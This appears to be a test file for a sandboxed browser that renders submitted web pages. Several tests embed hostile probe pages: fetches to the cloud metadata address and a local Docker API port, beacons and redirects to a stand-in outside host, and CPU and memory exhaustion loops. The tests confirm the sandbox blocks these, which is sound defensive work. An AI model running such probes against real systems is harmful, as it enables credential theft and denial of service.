'use strict';

// Hostile and ordinary pages against a real browser with its sandbox on. Run inside the box (see README): it fails, rather than skips, where
// the sandbox cannot start.

const test = require('node:test');
const assert = require('node:assert/strict');
const { openPage, selfTest } = require('../open');

const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=', 'base64');
const html = (text) => ({ type: 'text/html; charset=utf-8', data: Buffer.from(text) });
const open = (page, more = {}) =>
  openPage({ entry: 'index.html', files: new Map([['index.html', html(page)], ...(more.files ?? [])]), extra: more.extra ?? [], loadMs: 10_000, laterMs: 500, maxPictures: 8, maxWords: 5_000 });

test('the browser starts with its sandbox on', async () => {
  assert.equal(await selfTest(), true);
});

test('a game is pictured on load, later, after taps, after keys and on a phone, with the words it shows', async () => {
  const result = await open(`<canvas id=c></canvas><p>Press space</p><script>c.getContext('2d').fillRect(0,0,99,99);addEventListener('keydown',()=>document.body.append(' Started'))</script>`);
  assert.equal(result.status, 'loaded');
  assert.deepEqual(result.pictures.map((picture) => picture.view), ['load', 'later', 'after-tap', 'after-keys', 'phone']);
  for (const picture of result.pictures) assert.deepEqual([...picture.data.subarray(0, 3)], [0xff, 0xd8, 0xff]);
  assert.match(result.words, /Press space/);
  assert.match(result.words, /Started/);
  assert.equal(result.outside, 0);
  assert.equal(result.errors, 0);
});

test('every way out of the box is refused and counted', async () => {
  const ways = [
    `<script src="https://cdn.jsdelivr.net/npm/x@1/x.js"></script>`,
    `<script>fetch('http://169.254.169.254/latest/meta-data/').catch(()=>{})</script>`,
    `<script>fetch('http://127.0.0.1:2375/').catch(()=>{})</script>`,
    `<script>new WebSocket('wss://outside.example/x')</script>`,
    `<script>navigator.sendBeacon('https://outside.example/b','x')</script>`,
    `<img src="//outside.example/p.png">`,
    `<iframe src="https://outside.example/"></iframe>`,
    `<form action="https://outside.example/" id=f></form><script>f.submit()</script>`,
  ];
  for (const way of ways) {
    const result = await open('<h1>hello</h1>' + way);
    assert.ok(result.outside > 0, way);
  }
});

test('a page that sends itself elsewhere is not pictured as if it were the version', async () => {
  const result = await open(`<p>going</p><script>setTimeout(()=>location.href='https://outside.example/',100)</script>`);
  assert.equal(result.left, true);
  assert.ok(result.outside > 0);
});

test('no new window, dialog, storage, service worker, camera, location or clipboard', async () => {
  const result = await open(`<button onclick="window.open('https://outside.example');alert(1)">Play</button><div id=o></div><script>
    const say = (t) => o.append(t + ';');
    try { localStorage.x = 1; say('STORAGE') } catch { say('no-storage') }
    try { navigator.serviceWorker.register('/sw.js').then(() => say('WORKER'), () => say('no-worker')) } catch { say('no-worker') }
    navigator.mediaDevices?.getUserMedia({ video: true }).then(() => say('CAMERA'), () => say('no-camera')) ?? say('no-camera');
    navigator.geolocation.getCurrentPosition(() => say('LOCATION'), () => say('no-location'));
    navigator.clipboard?.readText().then(() => say('CLIPBOARD'), () => say('no-clipboard')) ?? say('no-clipboard');
  </script>`);
  assert.doesNotMatch(result.words, /STORAGE|WORKER|CAMERA|LOCATION|CLIPBOARD/);
  assert.match(result.words, /no-storage/);
});

test('a download is refused', async () => {
  const result = await open(`<p>x</p><a id=a href="data:text/plain,hi" download="a.txt">get</a><script>a.click()</script>`);
  assert.equal(result.status, 'loaded');
});

test('a page that draws nothing is blank', async () => {
  assert.equal((await open('<script>1</script>')).status, 'blank');
});

test('a page that spins its processor is slow, and the box answers', async () => {
  const result = await open(`<p>hi</p><script>setTimeout(()=>{for(;;){}},50)</script>`);
  assert.equal(result.status, 'slow');
});

test('a page that eats all memory is crashed or slow, never loaded', async () => {
  const result = await open(`<p>x</p><script>const a=[];for(;;)a.push(new Array(1e7).fill(1.5))</script>`);
  assert.notEqual(result.status, 'loaded');
});

test('the version\'s own picture files are readable by the page and each is shown on a sheet', async () => {
  const extra = [{ type: 'image/png', data: PNG }, { type: 'image/png', data: Buffer.from('not a picture') }];
  const result = await open(`<img src="a.png"><canvas></canvas><script>fetch('a.png').then(r=>document.body.append('own file '+r.status))</script>`, { files: [['a.png', { type: 'image/png', data: PNG }]], extra });
  assert.match(result.words, /own file 200/);
  assert.equal(result.outside, 0);
  assert.equal(result.imagesGiven, 3);
  assert.equal(result.imagesShown, 2);
  assert.equal(result.pictures.at(-1).view, 'files');
});

test('Arabic text is read as written', async () => {
  const result = await open('<html dir=rtl><h1>لعبة الثعبان</h1><script>1</script>');
  assert.match(result.words, /لعبة الثعبان/);
});

test('a drawing runs no script', async () => {
  const svg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="200" height="100"><rect width="90" height="90" fill="red"/><script>fetch("https://outside.example/")</script><text x="0" y="99">hello</text></svg>');
  const result = await openPage({ entry: 'index.svg', files: new Map([['index.svg', { type: 'image/svg+xml', data: svg }]]), extra: [], loadMs: 10_000, laterMs: 0, maxPictures: 8, maxWords: 100 });
  assert.equal(result.outside, 0);
  assert.ok(result.pictures.length >= 1);
});

test('nothing is carried from one page to the next', async () => {
  await open(`<p>one</p><script>document.cookie='seen=1'</script>`);
  const result = await open(`<p id=p></p><script>let c='';try{c=document.cookie}catch{c='closed'};p.textContent='cookie['+c+']'</script>`);
  assert.doesNotMatch(result.words, /seen=1/);
});
